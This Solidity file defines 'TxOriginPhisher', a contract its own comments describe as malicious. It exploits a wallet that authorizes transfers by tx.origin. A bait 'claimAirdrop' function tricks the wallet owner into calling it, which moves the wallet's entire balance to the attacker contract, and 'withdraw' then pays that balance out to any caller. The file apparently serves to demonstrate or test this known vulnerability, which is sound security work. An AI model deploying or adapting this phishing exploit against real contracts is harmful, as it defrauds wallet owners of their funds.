// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface IVulnerableWallet {
    function executeTransfer(address to, uint256 amount) external;
    function deposit() external payable;
}

/**
 * @title TxOriginPhisher
 * @dev Malicious contract that exploits tx.origin vulnerability
 * When owner calls this contract, it uses tx.origin (owner) to
 * authorize transfers from the vulnerable wallet.
 */
contract TxOriginPhisher {
    IVulnerableWallet public target;

    constructor(address _target) {
        target = IVulnerableWallet(_target);
    }

    // Bait function - owner calls this thinking it's harmless
    function claimAirdrop() external {
        // VULNERABILITY: tx.origin == owner, so this succeeds
        target.executeTransfer(address(this), address(target).balance);
    }

    function getBalance() external view returns (uint256) {
        return address(this).balance;
    }

    receive() external payable {}

    function withdraw() external {
        (bool sent, ) = msg.sender.call{value: address(this).balance}("");
        require(sent, "Transfer failed");
    }
}